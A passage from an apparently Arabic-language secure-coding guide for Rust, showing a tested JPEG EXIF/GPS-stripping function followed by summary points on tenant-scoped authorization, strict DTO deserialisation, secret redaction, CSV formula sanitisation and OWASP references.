        if marker == 0xD9 {
            if !seen_sof || pos != data.len() { return Err("frameless JPEG or trailing bytes"); }
            out.extend_from_slice(&data[marker_start..pos]);
            return Ok(out);
        }
        if is_standalone_jpeg_marker(marker) { out.extend_from_slice(&data[marker_start..pos]); continue; }
        if pos + 2 > data.len() { return Err("corrupt JPEG segment"); }
        let seg_len = u16::from_be_bytes([data[pos], data[pos + 1]]) as usize;
        if seg_len < 2 || pos + seg_len > data.len() { return Err("corrupt JPEG segment"); }
        let seg_end = pos + seg_len;
        if is_jpeg_sof_marker(marker) {
            if seg_len < 8 { return Err("corrupt SOF segment"); }
            let h = u16::from_be_bytes([data[pos + 3], data[pos + 4]]);
            let w = u16::from_be_bytes([data[pos + 5], data[pos + 6]]);
            if h == 0 || w == 0 { return Err("zero JPEG dimensions"); }
            seen_sof = true;
        }
        if marker == 0xDA {
            if !seen_sof { return Err("SOS before SOF"); }
            let next_pos = scan_jpeg_entropy_data(data, seg_end)?;
            out.extend_from_slice(&data[marker_start..next_pos]);
            pos = next_pos;
            continue;
        }
        if marker != 0xE1 { out.extend_from_slice(&data[marker_start..seg_end]); }
        pos = seg_end;
    }
    Err("missing JPEG EOI")
}

fn main() {
    let jpeg = [
        0xFF, 0xD8,
        0xFF, 0xFF, 0xE1, 0x00, 0x05, b'G', b'P', b'S',
        0xFF, 0xE0, 0x00, 0x04, b'O', b'K',
        0xFF, 0xC0, 0x00, 0x0B, 0x08, 0x00, 0x01, 0x00, 0x01, 0x01, 0x01, 0x11, 0x00,
        0xFF, 0xDA, 0x00, 0x04, 0x01, 0x00, 0x12, 0xFF, 0x00, 0x34, 0xFF, 0xD0, 0x56,
        0xFF, 0xD9,
    ];
    let expected = vec![
        0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x04, b'O', b'K',
        0xFF, 0xC0, 0x00, 0x0B, 0x08, 0x00, 0x01, 0x00, 0x01, 0x01, 0x01, 0x11, 0x00,
        0xFF, 0xDA, 0x00, 0x04, 0x01, 0x00, 0x12, 0xFF, 0x00, 0x34, 0xFF, 0xD0, 0x56,
        0xFF, 0xD9,
    ];
    assert_eq!(strip_jpeg_exif_segments(&jpeg).unwrap(), expected);
    assert!(strip_jpeg_exif_segments(&[0xFF, 0xD8, 0xFF, 0xD8, 0xFF, 0xD9]).is_err());
    let frameless = [0xFF, 0xD8, 0xFF, 0xDA, 0x00, 0x04, 0x01, 0x00, 0x12, 0xFF, 0xD9];
    assert!(strip_jpeg_exif_segments(&frameless).is_err());
    assert!(strip_jpeg_exif_segments(&[0xFF, 0xD8, 0xFF, 0xD9]).is_err());
    let mut trailing = jpeg.to_vec();
    trailing.extend_from_slice(b"junk");
    assert!(strip_jpeg_exif_segments(&trailing).is_err());
    println!("EXIF stripper verified");
    // EXIF stripper verified
}
```

</details>

---

- اربط كل استعلام وكل عملية حساسة بـ **`TenantId` و`UserId` المستخرَجين من الجلسة الموثَّقة** لا من جسم الطلب، وفعل **RLS** كخط دفاع ثانٍ لمنع `IDOR`/`BOLA` وتسريب بيانات المنظمات.
- افصل **DTOs** الطلبات والاستجابات بـ **`#[serde(deny_unknown_fields)]`** وأنواع نطاق مقيدة (`NonZeroU64`, `PageLimit`) لمنع **Mass Assignment** وثغرات منطق العمل وكشف جميع المستخدمين.
- غلّف كل سرّ في **`Redacted<T>`** يحجب القيمة في `Debug`/`Display`، اعزل ملفات الويب العامة عن `.env` و`/.git/` والنسخ الاحتياطية، عقّم خلايا `CSV` ضد حقن الصيغ، وجرّد بيانات `EXIF/GPS` عند رفع الصور.

**المصادر:** [OWASP Authorization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html)، [OWASP IDOR Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html)، [PortSwigger Access Control & Business Logic Labs](https://portswigger.net/web-security/access-control)، [Serde Container Attributes (`deny_unknown_fields`)](https://serde.rs/container-attrs.html)، [`docs.rs/secrecy`](https://docs.rs/secrecy/)، [`docs.rs/csv` (RFC 4180)](https://docs.rs/csv/)، [`docs.rs/cap-std` (Capability-Based FS)](https://docs.rs/cap-std/) | **السابق:** [6.1ج استرداد الحسابات والهوية المؤسسية (`Account Recovery`, `ActionTicket<K>` & `Enterprise M2M`)](01c-account-recovery-and-enterprise-identity.md) | **التالي:** [6.3 تزوير الطلبات عبر المواقع والدفاع متعدد الطبقات (`Deep CSRF`, `Clickjacking`, `CORS` & `CSWSH`)](03-csrf-clickjacking-cors-and-cswsh.md) | **الدليل:** [دليل المستوى](./README.md)
